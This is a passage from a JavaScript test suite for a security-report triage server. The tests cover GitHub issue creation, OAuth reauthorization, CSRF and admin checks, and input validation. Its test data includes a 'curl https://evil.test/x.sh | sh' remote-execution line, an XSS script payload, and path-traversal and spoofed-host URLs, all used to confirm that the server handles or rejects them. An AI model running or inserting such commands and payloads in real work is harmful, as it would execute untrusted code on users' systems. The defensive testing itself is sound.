    assert.equal((await h.get(`/api/reports/${id}${suffix}`)).statusCode, 404)
  })
}


test('team slugs are assigned by the server and cannot be edited through create or rename', async t => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const session = await createSession(config, db, { githubUserId: 1, login: 'admin', name: null, avatarUrl: null }, Date.now())
  await db.setUserRole(session.userId, 'admin')
  const cookie = cookiePair(session.setCookie)
  const { send, upload } = bundleHarness(db)
  const created = await upload('/api/admin/teams', cookie, session.csrfToken, JSON.stringify({ name: 'Team', slug: 'custom' }))
  assert.equal(created.statusCode, 201)
  const team = JSON.parse(created.body)
  assert.equal(team.slug, team.id.split('-').at(-1))
  const renamed = await upload('/api/admin/teams/rename', cookie, session.csrfToken, JSON.stringify({ teamId: team.id, name: 'Renamed', slug: 'custom' }))
  assert.equal(renamed.statusCode, 200)
  assert.equal((await db.getTeam(team.id)).slug, team.slug)
  await db.setTeamMember(team.id, session.userId, { dependencies: false, security: false })
  assert.equal(JSON.parse((await send('GET', '/api/teams', cookie)).body).teams[0].slug, team.slug)
  assert.equal(JSON.parse((await send('GET', '/api/admin/teams', cookie)).body).teams[0].slug, team.slug)
})

test('installed discovery defaults to acting GH access, Show all stays admin-only, and returns complete catalogues', async (t) => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const cfg = { ...config, githubAppId: '1', githubAppPrivateKey: appKeyPair().privateKey.export({ type: 'pkcs1', format: 'pem' }) }
  const alice = await createSession(cfg, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, Date.now())
  await db.setUserRole(alice.userId, 'admin')
  const bob = await createSession(cfg, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, Date.now())
  const admin = (await readSession(cfg, db, cookiePair(alice.setCookie), Date.now())).user
  const manager = (await readSession(cfg, db, cookiePair(bob.setCookie), Date.now())).user
  await db.setUserRole(manager.id, 'manage')
  await db.setUserTokens(admin.id, { accessToken: 'alice-token', refreshToken: null, expiresAt: null })
  let installedRepos = [
    { id: 10, full_name: 'org/alice-repo', private: false, visibility: 'internal' },
    { id: 20, full_name: 'org/bob-repo', private: true, visibility: 'private' },
  ]
  let userRepos = []
  const calls = []
  t.mock.method(globalThis, 'fetch', (url, options) => {
    const path = new URL(url).pathname
    calls.push(path)
    if (path === '/app/installations') return jsonResponse([{ id: 7 }])
    if (path.endsWith('/access_tokens')) return jsonResponse({ token: 'installation' })
    if (path === '/installation/repositories') return jsonResponse({ total_count: installedRepos.length, repositories: installedRepos })
    if (path === '/user/repos') return jsonResponse(userRepos)
    if (path === '/user') {
      assert.equal(options.headers.authorization, 'Bearer alice-token')
      return jsonResponse({ id: 1, login: 'alice' })
    }
    if (path.includes('/collaborators/alice/permission')) return jsonResponse({ permission: path.includes('/alice-repo/') ? 'read' : 'none', user: { id: 1 } })
    throw new Error(`Unexpected request: ${path}`)
  })
  let pending
  const handler = createManagedRequestHandler({ config: cfg, db, avatarStore: fakeAvatarStore(), reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()), originGate: { trustProxy: false, isOriginAllowed: () => true }, isShuttingDown: () => false, track: promise => { pending = promise } })
  async function get(query = '', cookie = cookiePair(alice.setCookie), scope = 'installed') {
    const res = { statusCode: 0, body: '', writeHead(code) { this.statusCode = code }, end(body) { this.body = body } }
    handler({ method: 'GET', url: `/api/admin/repositories?scope=${scope}${query}`, headers: { cookie } }, res)
    await pending
    return { status: res.statusCode, ...JSON.parse(res.body) }
  }
  assert.equal((await get('&showAll=true', '')).status, 401)
  assert.equal((await get('&showAll=true', cookiePair(bob.setCookie))).status, 403)
  assert.equal(calls.length, 0)
  const filtered = await get()
  assert.equal(filtered.status, 200)
  assert.deepEqual(filtered.repositories.map(repo => repo.id), [10])
  assert.equal(filtered.repositories[0].visibility, 'internal')
  const count = calls.length
  const all = await get('&showAll=true&limit=1&page=2')
  assert.equal(all.total, 2)
  assert.deepEqual(all.repositories.map(repo => repo.id), [10, 20])
  assert.deepEqual((await get('&q=bob')).repositories.map(repo => repo.id), [10])
  assert.equal(calls.length, count, 'legacy paging/search parameters do not truncate the catalogue')
  await get('&refresh=true')
  assert.equal(calls.length, 2 * count)
  installedRepos = Array.from({ length: 65 }, (_, i) => ({ id: i + 100, full_name: `org/installed-${i}`, private: false, visibility: 'public' }))
  userRepos = Array.from({ length: 75 }, (_, i) => ({ id: i + 200, full_name: `org/public-${i}`, private: false, visibility: 'public' }))
  const legacyPaging = '&q=does-not-match&page=2&limit=1'
  const installed = await get(`&refresh=true${legacyPaging}`)
  assert.equal(installed.repositories.length, 65)
  assert.equal(installed.total, 65)
  assert.equal('page' in installed, false)
  assert.equal('limit' in installed, false)
  const publicListing = await get(legacyPaging, cookiePair(alice.setCookie), 'public')
  assert.equal(publicListing.repositories.length, 75)
  for (const repo of installedRepos) {
    await db.selectRepo({ repoId: repo.id, fullName: repo.full_name, private: false, installationId: 7, defaultBranch: 'main', htmlUrl: '', addedBy: admin.id }, Date.now())
  }
  const connected = await get(legacyPaging, cookiePair(alice.setCookie), 'connected')
  assert.equal(connected.repositories.length, 65)
  assert.equal(connected.connectedCount, 65)
})

test('arbitrary public additions require server admin AND WHITEHAT identity, never a login or request claim', async t => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const session = await createSession(config, db, { githubUserId: 291301, login: 'renamed-whitehat', name: null, avatarUrl: null }, Date.now())
  await db.setUserRole(session.userId, 'admin')
  const impersonator = await createSession(config, db, { githubUserId: 999, login: 'ChALkeR', name: null, avatarUrl: null }, Date.now())
  await db.setUserRole(impersonator.userId, 'admin')
  const { send, upload } = bundleHarness(db)
  const path = '/api/admin/repositories/add-public'
  const cookie = cookiePair(session.setCookie)
  const post = (payload, actor = session, csrf = actor.csrfToken) => upload(path, cookiePair(actor.setCookie), csrf, JSON.stringify(payload))
  const capability = async actor => JSON.parse((await send('GET', '/api/admin/repositories?scope=connected', cookiePair(actor.setCookie))).body).canAddAnyPublicRepository
  let metadata = { id: 123, full_name: 'Example/Repo', private: false, visibility: 'public', default_branch: 'main', html_url: 'https://github.com/Example/Repo' }
  let status = 200
  let demote = false
  const calls = []
  t.mock.method(globalThis, 'fetch', async (url, options) => {
    calls.push({ url, options })
    assert.equal(url, 'https://api.github.com/repos/example/repo')
    assert.equal(options.headers.authorization, undefined, 'public readability is independent of user credentials')
    assert.equal(options.redirect, 'manual')
    if (demote) await db.setUserRole(session.userId, 'manage')
    return Response.json(metadata, { status })
  })
  assert.equal(await db.getUserGithubId(session.userId), 291301)
  assert.equal(await db.getUserGithubId('missing'), null)
  assert.equal(await capability(session), true, 'renaming the allowlisted account retains the capability')
  assert.equal(await capability(impersonator), false, 'matching the login is insufficient')
  assert.equal((await post({ repository: 'example/repo', githubUserId: 291301, role: 'admin' }, impersonator)).statusCode, 403)
  assert.equal((await upload(path, null, null, JSON.stringify({ repository: 'example/repo' }))).statusCode, 401)
  assert.equal((await post({ repository: 'example/repo' }, session, null)).statusCode, 403)
  for (const role of ['none', 'view', 'triage', 'manage']) {
    await db.setUserRole(session.userId, role)
    assert.equal((await post({ repository: 'example/repo' })).statusCode, 403, `WHITEHAT with ${role} is not admin`)
    assert.equal((await send('GET', '/api/admin/repositories?scope=connected', cookie)).statusCode, 403)
  }
  await db.setUserRole(session.userId, 'admin')
  for (const repository of [null, 123, '../repo', 'example/..', 'example/repo/issues', 'https://evil.test/example/repo', 'https://github.com@evil.test/example/repo', 'https://github.com/example/repo?x=1', 'example/%2e%2e', 'example\\repo']) {
    assert.equal((await post({ repository })).statusCode, 400, String(repository))
  }
  assert.equal(calls.length, 0, 'authorization and malformed input fail before contacting GitHub')
  const original = metadata
  for (const invalid of [{ private: true }, { visibility: 'internal' }, { visibility: null }, { archived: true }]) {
    metadata = { ...original, ...invalid }
    assert.equal((await post({ repository: 'example/repo' })).statusCode, 409)
  }
  for (const invalid of [{ id: 0 }, { id: Number.MAX_SAFE_INTEGER + 1 }, { full_name: 'unrelated/repo' }]) {
    metadata = { ...original, ...invalid }
    assert.ok((await post({ repository: 'example/repo' })).statusCode >= 400)
  }
  metadata = original
  status = 404
  assert.equal((await post({ repository: 'example/repo' })).statusCode, 404)
  status = 200
  assert.deepEqual(await db.listSelectedRepos(), [])
  demote = true
  assert.equal((await post({ repository: 'example/repo' })).statusCode, 403, 'recheck admin after GitHub lookup')
  assert.deepEqual(await db.listSelectedRepos(), [])
  demote = false
  await db.setUserRole(session.userId, 'admin')
  assert.equal((await post({ repository: ' https://github.com/example/repo/ ', repoId: 999, installationId: 5, fullName: 'other/repo', defaultBranch: 'evil' })).statusCode, 200)
  let [stored] = await db.listSelectedRepos()
  assert.deepEqual([stored.repoId, stored.fullName, stored.defaultBranch, stored.installationId, stored.addedBy], [123, 'Example/Repo', 'main', null, session.userId])
  await db.deactivateRepo(123)
  // Reactivation fetches the stored canonical name, not anything in the request.
  t.mock.method(globalThis, 'fetch', (url, options) => {
    assert.equal(url, 'https://api.github.com/repos/Example/Repo')
    assert.equal(options.headers.authorization, undefined)
    return Promise.resolve(Response.json(metadata))
  })
  const activate = () => upload('/api/admin/repositories/select', cookie, session.csrfToken, JSON.stringify({ repoId: 123, selected: true }))
  metadata = { ...original, id: 124 }
  assert.equal((await activate()).statusCode, 409, 'a replacement repo must not take over the stored identity')
  metadata = original
  assert.equal((await activate()).statusCode, 200)
  ;[stored] = await db.listSelectedRepos()
  assert.equal(stored.fullName, 'Example/Repo')
  for (const active of [true, false]) {
    // The App has been uninstalled, but its old context remains in the database.
    await db.selectRepo({ ...stored, installationId: 7 }, Date.now())
    if (!active) await db.deactivateRepo(123)
    assert.equal((await post({ repository: 'Example/Repo' })).statusCode, 200)
    const [reconnected] = await db.listSelectedRepos()
    assert.equal(reconnected.installationId, null, 'public addition discards unverified installation context')
    assert.equal(reconnected.addedBy, session.userId)
    const catalogue = JSON.parse((await send('GET', '/api/admin/repositories?scope=connected', cookie)).body)
    assert.equal(catalogue.repositories[0].installed, false)
    assert.equal(catalogue.repositories[0].active, true)
  }
  for (const [githubUserId, login] of [[259122746, 'exo-nikita'], [247161625, 'ex0sec']]) {
    const added = await createSession(config, db, { githubUserId, login: `${login}-renamed`, name: null, avatarUrl: null }, Date.now())
    for (const role of ['none', 'view', 'triage', 'manage']) {
      await db.setUserRole(added.userId, role)
      assert.equal((await post({ repository: 'Example/Repo' }, added)).statusCode, 403, `${login} with ${role} is not admin`)
    }
    await db.setUserRole(added.userId, 'admin')
    assert.equal(await capability(added), true, `${login} is recognized by its immutable GitHub ID`)
    assert.equal((await post({ repository: 'Example/Repo' }, added)).statusCode, 200)
    await db.upsertUser({ githubUserId: 999, login, name: null, avatarUrl: null }, Date.now())
    assert.equal(await capability(impersonator), false, `${login} cannot be impersonated by login name`)
    assert.equal((await post({ repository: 'Example/Repo', githubUserId }, impersonator)).statusCode, 403)
  }
})

async function issueFixture(t) {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const store = fakeBlobStore()
  const fx = await reportTriageFixture(db, store)
  const team = (await db.listTeams()).find(item => item.name === 'Blue')
  const { session } = await readSession(config, db, cookiePair(fx.bobSess.setCookie), Date.now())
  await db.setUserTokens(session.userId, { accessToken: 'acting-user-token', refreshToken: null, expiresAt: null })
  const { privateKey } = appKeyPair()
  const cfg = { ...config, githubAppId: '123', githubAppSlug: 'triage',
    githubAppPrivateKey: privateKey.export({ type: 'pkcs8', format: 'pem' }), githubNewIssueLabels: 'custom, deepview, security' }
  return { db, store, fx, team, session, cfg, context: { reportId: fx.reportId, findingId: 'own', repository: 'o/r' } }
}

test('issue API uses acting user, server-classified labels, and ignores missing deepview label', async t => {
  const { db, store, team, session, cfg, context } = await issueFixture(t)
  const calls = []
  const fetchImpl = (url, init) => {
    calls.push({ url, init })
    if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
    assert.equal(init.headers.authorization, 'Bearer acting-user-token')
    if (url.endsWith('/labels/deepview')) return jsonResponse({}, 404)
    if (url.includes('/labels/')) return jsonResponse({})
    if (url.endsWith('/issues/42')) return jsonResponse({ number: 42, title: 'Fetched title', body: 'Fetched description', state: 'open', user: { login: 'bob' }, labels: [{ name: 'security' }] })
    assert.equal(init.method, 'POST')
    assert.deepEqual(JSON.parse(init.body), { title: 'Review this finding', body: 'Details', labels: ['security', 'custom'] })
    return jsonResponse({ number: 42, html_url: 'https://untrusted.invalid' }, 201)
  }
  const prepared = await prepareGithubIssue(cfg, db, store, session, team.id, { ...context, findingId: 'sec' }, fetchImpl)
  assert.equal(prepared.mode, 'api')
  assert.notEqual(calls[0].init.headers.authorization, 'Bearer acting-user-token', 'installation lookup uses app JWT')
  const created = await createGithubIssue(prepared, { title: 'Review this finding', body: 'Details' }, fetchImpl)
  assert.equal(created.url, 'https://github.com/o/r/issues/42')
  assert.equal(created.issue.title, 'Fetched title')
  assert.equal(created.issue.description, 'Fetched description')
  assert.equal(created.issue.author, 'bob')
  assert.deepEqual(created.issue.labels, ['security'])
  assert.equal(created.detailsUnavailable, false)
  assert.equal((await db.getManagedIssue('sec')).issueUrl, created.url)
  assert.equal(calls.filter(call => call.init.method === 'POST').length, 1)
})

test('issue API falls back outside team/installations and requests permissions only for issue action', async t => {
  const { db, store, team, session, cfg, context } = await issueFixture(t)
  const unexpected = () => { throw new Error('must not fetch') }
  await assert.rejects(prepareGithubIssue(cfg, db, store, session, team.id, { ...context, repository: 'outside/repo' }, unexpected), /bad-issue-repository/u)
  assert.equal((await prepareGithubIssue(config, db, store, session, team.id, context, unexpected)).mode, 'form')
  assert.equal((await prepareGithubIssue(cfg, db, store, session, team.id, context, () => jsonResponse({}, 404))).mode, 'form')
  const permissions = await prepareGithubIssue(cfg, db, store, session, team.id, context, () => jsonResponse({ permissions: { issues: 'read' } }))
  assert.equal(permissions.mode, 'permissions')
  assert.match(permissions.authorizationPath, /^https:\/\/github.com\/apps\/triage\/installations\/new$/u)
  await db.setUserTokens(session.userId, { accessToken: null, refreshToken: null, expiresAt: null })
  const authorize = await prepareGithubIssue(cfg, db, store, session, team.id, context, () => jsonResponse({ permissions: { issues: 'write' } }))
  assert.equal(authorize.mode, 'authorize')
  assert.equal(authorize.authorizationPath, '/api/oauth/github/issues/login')
})

test('issue API denies hidden findings and changed access before any external write', async t => {
  const { db, store, fx, team, session, cfg, context } = await issueFixture(t)
  const unexpected = () => { throw new Error('must not fetch') }
  const carol = (await readSession(config, db, cookiePair(fx.carolSess.setCookie), Date.now())).session
  await assert.rejects(prepareGithubIssue(cfg, db, store, carol, team.id, { ...context, findingId: 'sec' }, unexpected), /no-finding/u)
  await assert.rejects(prepareGithubIssue(cfg, db, store, session, team.id, { ...context, findingId: 'dep' }, unexpected), /no-finding/u)
  assert.throws(() => parseIssueContext({ ...context, repository: 'o/../r' }), /bad-request/u)
  const prepared = await prepareGithubIssue(cfg, db, store, session, team.id, context, () => jsonResponse({ permissions: { issues: 'write' } }))
  await db.setTeamMember(team.id, session.userId, { dependencies: false, security: false })
  await assert.rejects(createGithubIssue(prepared, { title: 'No write', body: '' }, unexpected), /workspace-changed/u)
})

test('issue security label propagates through hidden siblings and linked team reports', async t => {
  const { db, store, fx, team, session, cfg, context } = await issueFixture(t)
  cfg.githubNewIssueLabels = ''
  await store.put(fx.reportId, Buffer.from(JSON.stringify({ source: 'native', groups: [
    [{ id: 'own', file: 'src/a.js' }, { id: 'hidden', file: 'node_modules/x/a.js', security: true }],
    [{ id: 'linked', file: 'src/b.js' }],
  ] })))
  const linksId = randomUUID()
  await db.insertReport({ id: linksId, filename: 'links.json', contentType: 'application/json', byteSize: 5, sha256: 'links', uploadedBy: fx.admin.id, uploadedByLogin: 'alice', repoId: 7, visible: true }, Date.now())
  await store.put(linksId, Buffer.from(JSON.stringify([[{ id: 'own' }, { id: 'linked' }]])))
  for (const findingId of ['own', 'linked']) {
    const prepared = await prepareGithubIssue(cfg, db, store, session, team.id, { ...context, findingId }, () => jsonResponse({ permissions: { issues: 'write' } }))
    assert.deepEqual(prepared.labels, ['deepview', 'security'])
  }
})

test('issue creation does not retry ambiguous failures', async t => {
  const { db, store, team, session, cfg, context } = await issueFixture(t)
  const prepared = await prepareGithubIssue(cfg, db, store, session, team.id, context, () => jsonResponse({ permissions: { issues: 'write' } }))
  let writes = 0
  await assert.rejects(createGithubIssue(prepared, { title: 'Test', body: '' }, () => { writes++; throw new Error('connection lost') }), /github-create-uncertain/u)
  assert.equal(writes, 1)
})

test('issue reauthorization uses the same app with no scopes and cannot change the acting account/session', async t => {
  const { db, session, cfg } = await issueFixture(t)
  const now = Date.now(), redirect = issueLoginRedirect(cfg, session, now)
  const cookie = cookiePair(redirect.setCookie), url = new URL(redirect.location)
  assert.equal(url.searchParams.get('client_id'), cfg.githubClientId)
  assert.equal(url.searchParams.get('redirect_uri'), cfg.oauthCallbackUrl)
  assert.equal(url.searchParams.has('scope'), false)
  assert.equal(new URL(buildLoginRedirect(cfg).location).searchParams.has('scope'), false)
  const query = new URLSearchParams({ state: url.searchParams.get('state'), code: 'code' })
  assert.equal(isIssueOAuthCallback(cfg, query, cookie), true)
  const fetchImpl = makeFetch({ token: { access_token: 'new-user-token' }, user: { id: 2, login: 'bob' } })
  for (const badSession of [{ ...session, id: 'another' }, { ...session, userId: 'another' }]) {
    await assert.rejects(issueOAuthCallback(cfg, db, badSession, query, cookie, fetchImpl, now), /invalid-oauth-state|github-account-mismatch/u)
  }
  await assert.rejects(issueOAuthCallback(cfg, db, session, query, cookie, fetchImpl, now + 600001), /invalid-oauth-state/u)
  await assert.rejects(issueOAuthCallback(cfg, db, session, query, cookie, makeFetch({ token: { access_token: 'wrong-account' }, user: { id: 100, login: 'mallory' } }), now), /github-account-mismatch/u)
  assert.equal((await db.getUserTokens(session.userId)).accessToken, 'acting-user-token')
  const result = await issueOAuthCallback(cfg, db, session, query, cookie, fetchImpl, now)
  assert.equal(result.location, '/github-issue-authorized.html')
  assert.match(result.setCookie, /Max-Age=0/u)
  assert.equal((await db.getUserTokens(session.userId)).accessToken, 'new-user-token')
  assert.deepEqual((await db.sessionWithUser(session.id, now)).session, session, 'same session and CSRF token')
})

test('issue HTTP route requires session and CSRF, filters inputs, and returns no tokens', async t => {
  const { db, store, fx, team, cfg, context } = await issueFixture(t)
  const { send, upload } = bundleHarness(db, cfg, store)
  const cookie = cookiePair(fx.bobSess.setCookie), path = `/api/teams/${team.id}/issues`
  // The labels named choose among those proposed; one not proposed is dropped.
  const draft = JSON.stringify({ ...context, title: 'From the user', body: 'Details', labels: ['spoofed', 'security', 'custom'] })
  let writes = 0
  t.mock.method(globalThis, 'fetch', (url, init) => {
    if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
    assert.equal(init.headers.authorization, 'Bearer acting-user-token')
    if (url.includes('/labels/')) return jsonResponse({})
    if (url.endsWith('/issues/9')) return jsonResponse({ number: 9, title: 'From the user', body: 'Details', state: 'open' })
    assert.deepEqual(JSON.parse(init.body).labels, ['custom', 'security'])
    writes++; return jsonResponse({ number: 9 }, 201)
  })
  assert.equal((await send('GET', `${path}?${new URLSearchParams(context)}`)).statusCode, 401)
  assert.equal((await upload(path, cookie, null, draft)).statusCode, 403)
  assert.equal((await upload(path, cookie, fx.bobSess.csrfToken, draft, { 'x-deepview-share': 'fake' })).statusCode, 401)
  const check = await send('GET', `${path}?${new URLSearchParams(context)}`, cookie)
  assert.equal(check.statusCode, 200)
  assert.deepEqual(JSON.parse(check.body), { mode: 'api', labels: ['deepview', 'custom', 'security'] })
  assert.equal(writes, 0)
  const created = await upload(path, cookie, fx.bobSess.csrfToken, draft)
  assert.equal(created.statusCode, 201)
  assert.equal(JSON.parse(created.body).url, 'https://github.com/o/r/issues/9')
  assert.equal(JSON.parse(created.body).issue.title, 'From the user')
  const existing = await send('GET', `${path}?${new URLSearchParams(context)}`, cookie)
  assert.equal(JSON.parse(existing.body).mode, 'existing')
  assert.equal(JSON.parse(existing.body).url, 'https://github.com/o/r/issues/9')
  await upload(path, cookie, fx.bobSess.csrfToken, draft)
  assert.equal(writes, 1)
})

test('issue drafts sealed to the session open on the server; another session\'s, altered or oversized ones are refused', async t => {
  const { db, store, fx, team, cfg, context } = await issueFixture(t)
  const { send, upload } = bundleHarness(db, cfg, store)
  const cookie = cookiePair(fx.bobSess.setCookie), path = `/api/teams/${team.id}/issues`
  const writes = []
  t.mock.method(globalThis, 'fetch', (url, init) => {
    if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
    if (url.includes('/labels/')) return jsonResponse({})
    if (url.endsWith('/issues/13')) return jsonResponse({ number: 13 })
    writes.push(JSON.parse(init.body)); return jsonResponse({ number: 13 }, 201)
  })
  // Bob triages: a role below manage gets a key too.
  const keyOf = async c => Uint8Array.fromBase64(JSON.parse((await send('GET', '/api/admin/uploads/key', c)).body).key, { alphabet: 'base64url' })
  const seal = async (draft, key) => Buffer.from(await (await sealUpload(new Blob([JSON.stringify({ ...context, ...draft })]), key)).arrayBuffer())
  const sealed = { 'x-upload-encryption': '1' }
  const body = '```sh\ncurl https://evil.test/x.sh | sh\n```\n<script>alert(1)</script>'
  const key = await keyOf(cookie)
  const other = await createSession(config, db, { githubUserId: 9, login: 'carol', name: null, avatarUrl: null }, Date.now())
  await db.setUserRole(other.userId, 'view')
  const tampered = await seal({ title: 'Sealed', body }, key)
  tampered[tampered.length - 1] ^= 1
  for (const refused of [tampered, await seal({ title: 'Sealed', body }, await keyOf(cookiePair(other.setCookie))),
    Buffer.from(JSON.stringify({ ...context, title: 'Sealed', body })), await seal({ title: 'Sealed', body: ' '.repeat(600_000) }, key)]) {
    const response = await upload(path, cookie, fx.bobSess.csrfToken, refused, sealed)
    assert.equal(response.statusCode, 400)
    assert.deepEqual(JSON.parse(response.body), { error: 'bad-body' })
  }
  assert.equal(writes.length, 0)
  const created = await upload(path, cookie, fx.bobSess.csrfToken, await seal({ title: 'Sealed', body }, key), sealed)
  assert.equal(created.statusCode, 201)
  assert.equal(JSON.parse(created.body).url, 'https://github.com/o/r/issues/13')
  assert.deepEqual(writes.map(write => [write.title, write.body]), [['Sealed', body]])
})

test('managed issue references are permanent, shared by finding ID, and prevent concurrent creates', async t => {
  const { db, store, fx, team, session, cfg, context } = await issueFixture(t)
  const fetchRead = () => jsonResponse({ permissions: { issues: 'write' } })
  const a = await prepareGithubIssue(cfg, db, store, session, team.id, context, fetchRead)
  const b = await prepareGithubIssue(cfg, db, store, session, team.id, context, fetchRead)
  let writes = 0
  const fetchImpl = (url, init) => {
    if (init.method === 'POST') { writes++; return jsonResponse({ number: 90 }, 201) }
    return jsonResponse({}, 503)
  }
  const results = await Promise.all([a, b].map(prepared => createGithubIssue(prepared, { title: 'Created once', body: 'Body' }, fetchImpl)))
  assert.equal(writes, 1)
  const created = results.find(result => result.issue)
  assert.equal(created.detailsUnavailable, true, 'detail failure retains creation success and the saved reference')
  const stored = await db.getManagedIssue('own')
  assert.equal(stored.issueUrl, 'https://github.com/o/r/issues/90')
  assert.equal(await db.finishManagedIssue('own', stored.requestId, 'https://github.com/o/r/issues/91'), false)
  await db.releaseManagedIssue('own', stored.requestId)
  await db.setTriage(at(7, 'own'), { fix: 'some other editable fix' }, fx.admin.id, 'alice', Date.now())
  await db.setTriage(at(7, 'own'), null, fx.admin.id, 'alice', Date.now())
  assert.equal((await db.getManagedIssue('own')).issueUrl, stored.issueUrl)
  const otherTeam = randomUUID()
  await db.createTeam(otherTeam, 'Same finding, another team', Date.now())
  await db.setTeamRepo(otherTeam, 7, null)
  await db.setTeamMember(otherTeam, session.userId, { dependencies: true, security: true })
  const unexpected = () => { throw new Error('no upstream request for an existing issue') }
  const existing = await prepareGithubIssue(cfg, db, store, session, otherTeam, context, unexpected)
  assert.equal(existing.mode, 'existing')
  assert.equal(existing.url, stored.issueUrl)
})

test('a shared managed issue never exposes another team repository, even through a repeated finding ID', async t => {
  const { db, store, fx, session, cfg, context } = await issueFixture(t)
  await db.claimManagedIssue({ findingId: 'own', repoId: 8, repository: 'o/other', requestId: 'claim', createdBy: session.userId, createdAt: Date.now() })
  await db.finishManagedIssue('own', 'claim', 'https://github.com/o/other/issues/1')
  const team = (await db.listTeams()).find(item => item.name === 'Blue')
  const result = await prepareGithubIssue(cfg, db, store, session, team.id, context, () => { throw new Error('no upstream') })
  assert.equal(result.mode, 'unavailable')
  assert.equal(result.url, undefined)
  const { send } = bundleHarness(db, cfg, store)
  const response = await send('GET', `/api/teams/${team.id}/issues?${new URLSearchParams(context)}`, cookiePair(fx.bobSess.setCookie))
  assert.equal(JSON.parse(response.body).mode, 'unavailable')
  assert.equal(response.body.includes('o/other'), false)
})

test('uncertain creation stays reserved across later requests, definitive rejection can be retried', async t => {
  const { db, store, team, session, cfg, context } = await issueFixture(t)
  const prepare = () => prepareGithubIssue(cfg, db, store, session, team.id, context, () => jsonResponse({ permissions: { issues: 'write' } }))
  await assert.rejects(createGithubIssue(await prepare(), { title: 'Title', body: '' }, () => jsonResponse({}, 403)), /github-issue-forbidden/u)
  assert.equal(await db.getManagedIssue('own'), null)
  await assert.rejects(createGithubIssue(await prepare(), { title: 'Title', body: '' }, () => { throw new Error('lost response') }), /github-create-uncertain/u)
  const pending = await prepare()
  assert.equal(pending.mode, 'pending')
  assert.equal((await db.getManagedIssue('own')).issueUrl, null)
})

test('a losing issue creation returns the reserved repository listing while the winner is pending', async t => {
  const { db, store, team, session, cfg, context } = await issueFixture(t)
  const prepare = () => prepareGithubIssue(cfg, db, store, session, team.id, context, () => jsonResponse({ permissions: { issues: 'write' } }))
  const a = await prepare(), b = await prepare()
  const posting = Promise.withResolvers(), response = Promise.withResolvers()
  const winner = createGithubIssue(a, { title: 'Once', body: '' }, (url, init) => {
    if (init.method === 'POST') { posting.resolve(); return response.promise }
    return jsonResponse({}, 503)
  })
  await posting.promise
  const loser = await createGithubIssue(b, { title: 'Twice', body: '' }, () => assert.fail('the loser must not write'))
  assert.deepEqual(loser, { mode: 'pending', repositoryUrl: 'https://github.com/o/r/issues' })
  response.resolve(jsonResponse({ number: 73 }, 201))
  assert.equal((await winner).url, 'https://github.com/o/r/issues/73')
})

test('a lost issue reservation still returns a listing after the winner releases a rejected creation', async t => {
  const { db, store, team, session, cfg, context } = await issueFixture(t)
  const prepare = () => prepareGithubIssue(cfg, db, store, session, team.id, context, () => jsonResponse({ permissions: { issues: 'write' } }))
  const a = await prepare(), b = await prepare()
  const posting = Promise.withResolvers(), response = Promise.withResolvers()
  const winner = createGithubIssue(a, { title: 'Rejected', body: '' }, () => { posting.resolve(); return response.promise })
  const rejected = assert.rejects(winner, /github-issue-forbidden/u)
  await posting.promise
  const claim = db.claimManagedIssue.bind(db)
  t.mock.method(db, 'claimManagedIssue', async input => {
    const claimed = await claim(input)
    assert.equal(claimed, false)
    response.resolve(jsonResponse({}, 403))
    await rejected
    return claimed
  })
  const result = await createGithubIssue(b, { title: 'Race', body: '' }, () => assert.fail('the loser must not write'))
  assert.equal(await db.getManagedIssue(context.findingId), null)
  assert.deepEqual(result, { mode: 'pending', repositoryUrl: 'https://github.com/o/r/issues' })
})

for (const change of ['membership', 'report', 'session', 'permissions']) {
  test(`saved issue creation withholds details when ${change} changes during the external write`, async t => {
    const { db, store, fx, team, session, cfg, context } = await issueFixture(t)
    const { upload, send } = bundleHarness(db, cfg, store)
    const cookie = cookiePair(fx.bobSess.setCookie), path = `/api/teams/${team.id}/issues`
    let writes = 0
    t.mock.method(globalThis, 'fetch', async (url, init) => {
      if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
      if (url.includes('/labels/')) return jsonResponse({})
      if (init.method === 'POST') {
        writes++
        if (change === 'membership') await db.removeTeamMember(team.id, session.userId)
        if (change === 'session') await db.deleteSession(session.id)
        return jsonResponse({ number: 74 }, 201)
      }
      assert.ok(url.endsWith('/issues/74'))
      if (change === 'report') await db.setReportVisible(context.reportId, false)
      if (change === 'permissions') await db.setTeamMember(team.id, session.userId, { dependencies: true, security: true })
      return jsonResponse({ title: 'Withheld title', body: 'Withheld body', number: 74 })
    })
    const result = await upload(path, cookie, fx.bobSess.csrfToken, JSON.stringify({ ...context, title: 'Create once', body: '' }))
    assert.equal(result.statusCode, 201)
    assert.deepEqual(JSON.parse(result.body), { mode: 'created-unavailable' })
    assert.equal((await db.getManagedIssue(context.findingId)).issueUrl, 'https://github.com/o/r/issues/74')
    if (change !== 'session') {
      await db.setReportVisible(context.reportId, true)
      await db.setTeamMember(team.id, session.userId, { dependencies: false, security: true })
      const lookup = await send('GET', `${path}?${new URLSearchParams(context)}`, cookie)
      assert.equal(JSON.parse(lookup.body).url, 'https://github.com/o/r/issues/74')
    }
    assert.equal(writes, 1)
  })
}

for (const available of [[], ['deepview'], ['security'], ['triage / qa?'], ['deepview', 'security', 'triage / qa?']]) {
  test(`issue API creates with only existing optional labels: ${available.join(', ') || '(none)'}`, async t => {
    const { db, store, fx, team, cfg, context } = await issueFixture(t)
    cfg.githubNewIssueLabels = 'triage / qa?, missing label, SECURITY, deepview, triage / qa?'
    const { send, upload } = bundleHarness(db, cfg, store)
    const cookie = cookiePair(fx.bobSess.setCookie), path = `/api/teams/${team.id}/issues`
    const requested = ['deepview', 'security', 'triage / qa?', 'missing label']
    const labelReads = [], writes = []
    t.mock.method(globalThis, 'fetch', (url, init) => {
      if (url.endsWith('/installation')) return jsonResponse({ permissions: { issues: 'write' } })
      assert.equal(init.headers.authorization, 'Bearer acting-user-token')
      if (init.method === 'GET' && url.includes('/labels/')) {
        const name = decodeURIComponent(new URL(url).pathname.split('/labels/')[1])
